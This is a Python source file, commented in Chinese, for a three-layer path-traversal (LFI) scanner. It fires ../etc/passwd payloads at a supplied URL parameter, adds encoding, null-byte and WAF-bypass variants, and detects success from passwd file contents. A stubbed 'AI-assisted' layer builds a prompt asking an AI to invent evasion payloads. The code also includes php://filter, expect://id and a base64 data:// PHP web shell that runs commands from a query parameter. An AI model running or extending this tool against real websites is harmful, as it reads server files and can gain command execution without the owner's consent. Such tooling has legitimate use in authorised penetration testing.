"""
智能 Payload 引擎
- 第1层：规则引擎（快速）
- 第2层：自适应探测（智能）
- 第3层：AI辅助生成（创新）
"""

import requests
import re
from typing import List, Dict, Optional, Tuple
from dataclasses import dataclass
import time


@dataclass
class PayloadResult:
    """Payload 测试结果"""
    success: bool
    payload: str
    response_length: int
    response_snippet: str
    confidence: float  # 0-1，置信度
    method: str  # 'rule', 'adaptive', 'ai'
    evidence: List[str]  # 成功的证据


class SmartPayloadEngine:
    """智能 Payload 引擎"""
    
    def __init__(self):
        self.timeout = 5
        self.max_retries = 3
    
    # ==================== 第1层：规则引擎 ====================
    
    def verify_lfi(self, url: str, param_name: str) -> Optional[PayloadResult]:
        """
        验证路径遍历漏洞（LFI）
        第1层：使用预定义规则快速测试
        """
        print(f"\n[第1层] 规则引擎测试 - {param_name}")
        
        # 获取基准响应
        try:
            baseline = requests.get(url, timeout=self.timeout)
            baseline_length = len(baseline.content)
            baseline_is_image = 'image' in baseline.headers.get('Content-Type', '')
        except:
            return None
        
        # 预定义的 payload 规则
        rule_payloads = [
            "../../etc/passwd",
            "../../../etc/passwd",
            "../../../../etc/passwd",
            "../../../../../etc/passwd",
            "../../../../../../etc/passwd",
            "../../../../../../../etc/passwd",
        ]
        
        for payload in rule_payloads:
            result = self._test_lfi_payload(url, param_name, payload, baseline_length, baseline_is_image)
            if result and result.success:
                result.method = 'rule'
                print(f"  ✅ 规则引擎成功: {payload}")
                return result
        
        print(f"  ❌ 规则引擎失败")
        return None
    
    def _test_lfi_payload(self, url: str, param_name: str, payload: str, 
                          baseline_length: int, baseline_is_image: bool) -> Optional[PayloadResult]:
        """测试单个 LFI payload"""
        # 构建测试URL
        if '?' in url:
            base_url = url.split('?')[0]
            # 解析现有参数
            from urllib.parse import urlparse, parse_qs
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            # 替换目标参数
            test_params = []
            for k, v in params.items():
                if k == param_name:
                    test_params.append(f"{k}={payload}")
                else:
                    test_params.append(f"{k}={v[0] if v else ''}")
            test_url = f"{base_url}?{'&'.join(test_params)}"
        else:
            test_url = f"{url}?{param_name}={payload}"
        
        try:
            resp = requests.get(test_url, timeout=self.timeout)
            content = resp.text
            
            # 检测成功标志
            lfi_indicators = [
                ('root:x:', 'root用户条目'),
                ('daemon:', 'daemon用户'),
                ('/bin/bash', 'bash shell路径'),
                ('/bin/sh', 'sh shell路径'),
                ('nobody:', 'nobody用户'),
                ('/sbin/nologin', 'nologin路径'),
            ]
            
            evidence = []
            for indicator, desc in lfi_indicators:
                if indicator in content:
                    evidence.append(desc)
            
            # 判断成功
            if len(evidence) >= 2:  # 至少2个证据
                # 注意：有些网站会伪装Content-Type，所以即使是image/jpeg也可能是文本
                # 关键是看内容是否包含证据
                confidence = min(1.0, len(evidence) / 3)  # 3个证据=100%置信度
                return PayloadResult(
                    success=True,
                    payload=payload,
                    response_length=len(content),
                    response_snippet=content[:200],
                    confidence=confidence,
                    method='rule',
                    evidence=evidence
                )
            
            return None
        
        except Exception as e:
            return None
    
    # ==================== 第2层：自适应探测 ====================
    
    def adaptive_lfi(self, url: str, param_name: str) -> Optional[PayloadResult]:
        """
        自适应路径遍历探测
        第2层：智能调整深度和编码
        """
        print(f"\n[第2层] 自适应探测 - {param_name}")
        
        # 获取基准
        try:
            baseline = requests.get(url, timeout=self.timeout)
            baseline_length = len(baseline.content)
            baseline_is_image = 'image' in baseline.headers.get('Content-Type', '')
        except:
            return None
        
        # 1. 自适应深度探测（1-10层）
        print("  [2.1] 深度探测...")
        for depth in range(1, 11):
            payload = "../" * depth + "etc/passwd"
            result = self._test_lfi_payload(url, param_name, payload, baseline_length, baseline_is_image)
            if result and result.success:
                result.method = 'adaptive-depth'
                print(f"  ✅ 深度探测成功: 深度={depth}")
                return result
        
        # 2. 编码绕过
        print("  [2.2] 编码绕过...")
        encoding_payloads = [
            ("URL编码", "..%2F..%2F..%2Fetc%2Fpasswd"),
            ("双重编码", "..%252F..%252F..%252Fetc%252Fpasswd"),
            ("点号绕过", "....//....//....//etc/passwd"),
            ("混合斜杠", "..//..//..//etc/passwd"),
        ]
        
        for name, payload in encoding_payloads:
            result = self._test_lfi_payload(url, param_name, payload, baseline_length, baseline_is_image)
            if result and result.success:
                result.method = f'adaptive-{name}'
                print(f"  ✅ {name}成功")
                return result
        
        # 3. NULL字节（PHP < 5.3）
        print("  [2.3] NULL字节...")
        for depth in range(2, 6):
            payload = "../" * depth + "etc/passwd%00"
            result = self._test_lfi_payload(url, param_name, payload, baseline_length, baseline_is_image)
            if result and result.success:
                result.method = 'adaptive-null'
                print(f"  ✅ NULL字节成功")
                return result
        
        print(f"  ❌ 自适应探测失败")
        return None
    
    # ==================== 第3层：AI辅助生成 ====================
    
    def ai_assisted_payload(self, url: str, param_name: str, 
                           failed_payloads: List[str]) -> Optional[PayloadResult]:
        """
        AI辅助 Payload 生成
        第3层：当前两层都失败时，使用AI分析并生成新payload
        """
        print(f"\n[第3层] AI辅助生成 - {param_name}")
        
        # 分析失败的 payload
        analysis = self._analyze_failures(url, param_name, failed_payloads)
        
        # 生成AI提示
        prompt = self._generate_ai_prompt(url, param_name, analysis)
        
        print(f"  [AI分析]")
        print(f"    目标: {url}")
        print(f"    参数: {param_name}")
        print(f"    失败payload数: {len(failed_payloads)}")
        print(f"    分析结果: {analysis}")
        
        # TODO: 这里可以集成真正的AI模型（OpenAI/Claude/本地模型）
        # 现在先返回基于规则的"智能"payload
        ai_payloads = self._generate_smart_payloads(analysis)
        
        print(f"  [AI生成] {len(ai_payloads)} 个候选payload")
        
        # 测试AI生成的payload
        baseline_length = 0
        baseline_is_image = False
        try:
            baseline = requests.get(url, timeout=self.timeout)
            baseline_length = len(baseline.content)
            baseline_is_image = 'image' in baseline.headers.get('Content-Type', '')
        except:
            pass
        
        for i, payload in enumerate(ai_payloads, 1):
            print(f"  [测试 {i}/{len(ai_payloads)}] {payload[:50]}...")
            result = self._test_lfi_payload(url, param_name, payload, baseline_length, baseline_is_image)
            if result and result.success:
                result.method = 'ai-assisted'
                print(f"  ✅ AI辅助成功!")
                return result
        
        print(f"  ❌ AI辅助失败")
        return None
    
    def _analyze_failures(self, url: str, param_name: str, 
                         failed_payloads: List[str]) -> Dict:
        """分析失败的payload，提取特征"""
        analysis = {
            'url_structure': self._analyze_url_structure(url),
            'param_position': 'query',  # 简化，实际可以更复杂
            'failed_patterns': [],
            'possible_filters': [],
        }
        
        # 分析失败模式
        has_relative = any('../' in p for p in failed_payloads)
        has_absolute = any(p.startswith('/') for p in failed_payloads)
        has_encoded = any('%' in p for p in failed_payloads)
        
        if has_relative:
            analysis['failed_patterns'].append('relative_path')
        if has_absolute:
            analysis['failed_patterns'].append('absolute_path')
        if has_encoded:
            analysis['failed_patterns'].append('url_encoded')
        
        # 推测可能的过滤器
        if has_relative and has_encoded:
            analysis['possible_filters'].append('path_traversal_filter')
        
        return analysis
    
    def _analyze_url_structure(self, url: str) -> Dict:
        """分析URL结构"""
        from urllib.parse import urlparse
        parsed = urlparse(url)
        
        return {
            'scheme': parsed.scheme,
            'domain': parsed.netloc,
            'path': parsed.path,
            'has_extension': '.' in parsed.path.split('/')[-1] if parsed.path else False,
            'extension': parsed.path.split('.')[-1] if '.' in parsed.path else None,
        }
    
    def _generate_ai_prompt(self, url: str, param_name: str, analysis: Dict) -> str:
        """生成AI提示（用于未来集成真正的AI）"""
        prompt = f"""
你是一个渗透测试专家。请分析以下信息并生成新的路径遍历payload：

目标URL: {url}
参数名: {param_name}
URL结构: {analysis['url_structure']}
失败的模式: {analysis['failed_patterns']}
可能的过滤器: {analysis['possible_filters']}

请生成5-10个创新的payload，考虑：
1. 不同的编码方式（URL编码、双重编码、Unicode）
2. 不同的路径深度
3. 绕过常见WAF的技巧
4. 特定于该网站结构的payload

返回格式：每行一个payload
"""
        return prompt
    
    def _generate_smart_payloads(self, analysis: Dict) -> List[str]:
        """
        基于分析生成智能payload
        （这是AI的简化版本，未来可以替换为真正的AI模型）
        """
        payloads = []
        
        # 基于URL扩展名生成
        ext = analysis['url_structure'].get('extension')
        if ext == 'php':
            # PHP特定的绕过
            payloads.extend([
                "php://filter/convert.base64-encode/resource=../../../../etc/passwd",
                "php://filter/read=string.rot13/resource=../../../../etc/passwd",
                "expect://id",
                "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
            ])
        
        # 深度变化 + 多种编码组合
        for depth in range(1, 8):
            base = "../" * depth + "etc/passwd"
            
            # 标准
            payloads.append(base)
            
            # 点号变形
            payloads.append("." * (depth * 2) + "/" * depth + "etc/passwd")
            
            # 混合编码
            payloads.append(base.replace('../', '%2e%2e/'))
            payloads.append(base.replace('../', '..%2f'))
            
            # Unicode编码
            payloads.append(base.replace('../', '%u002e%u002e%u002f'))
            
            # 反斜杠（Windows）
            payloads.append(base.replace('/', '\\'))
        
        # 绝对路径
        payloads.extend([
            "/etc/passwd",
            "file:///etc/passwd",
            "/etc/passwd%00",
            "/etc/passwd%00.jpg",
        ])
        
        # 特殊协议
        payloads.extend([
            "file://etc/passwd",
            "file:////etc/passwd",
        ])
        
        return payloads
    
    # ==================== 主验证接口 ====================
    
    def verify_vulnerability(self, vuln_type: str, url: str, param_name: str) -> Optional[PayloadResult]:
        """
        主验证接口 - 三层验证
        """
        print(f"\n{'='*80}")
        print(f"开始智能验证: {vuln_type}")
        print(f"目标: {url}")
        print(f"参数: {param_name}")
        print(f"{'='*80}")
        
        failed_payloads = []
        
        # 第1层：规则引擎
        if vuln_type == 'path_traversal':
            result = self.verify_lfi(url, param_name)
            if result:
                print(f"\n✅ 验证成功 (第1层-规则引擎)")
                return result
            
            # 收集失败的payload
            failed_payloads.extend([
                "../../etc/passwd",
                "../../../etc/passwd",
                "../../../../etc/passwd",
            ])
        
        # 第2层：自适应探测
        if vuln_type == 'path_traversal':
            result = self.adaptive_lfi(url, param_name)
            if result:
                print(f"\n✅ 验证成功 (第2层-自适应探测)")
                return result
            
            # 收集更多失败的payload
            failed_payloads.extend([
                "..%2F..%2F..%2Fetc%2Fpasswd",
                "....//....//....//etc/passwd",
            ])
        
        # 第3层：AI辅助
        if vuln_type == 'path_traversal':
            result = self.ai_assisted_payload(url, param_name, failed_payloads)
            if result:
                print(f"\n✅ 验证成功 (第3层-AI辅助)")
                return result
        
        print(f"\n❌ 所有层级验证都失败")
        return None


# 导出
__all__ = ['SmartPayloadEngine', 'PayloadResult']
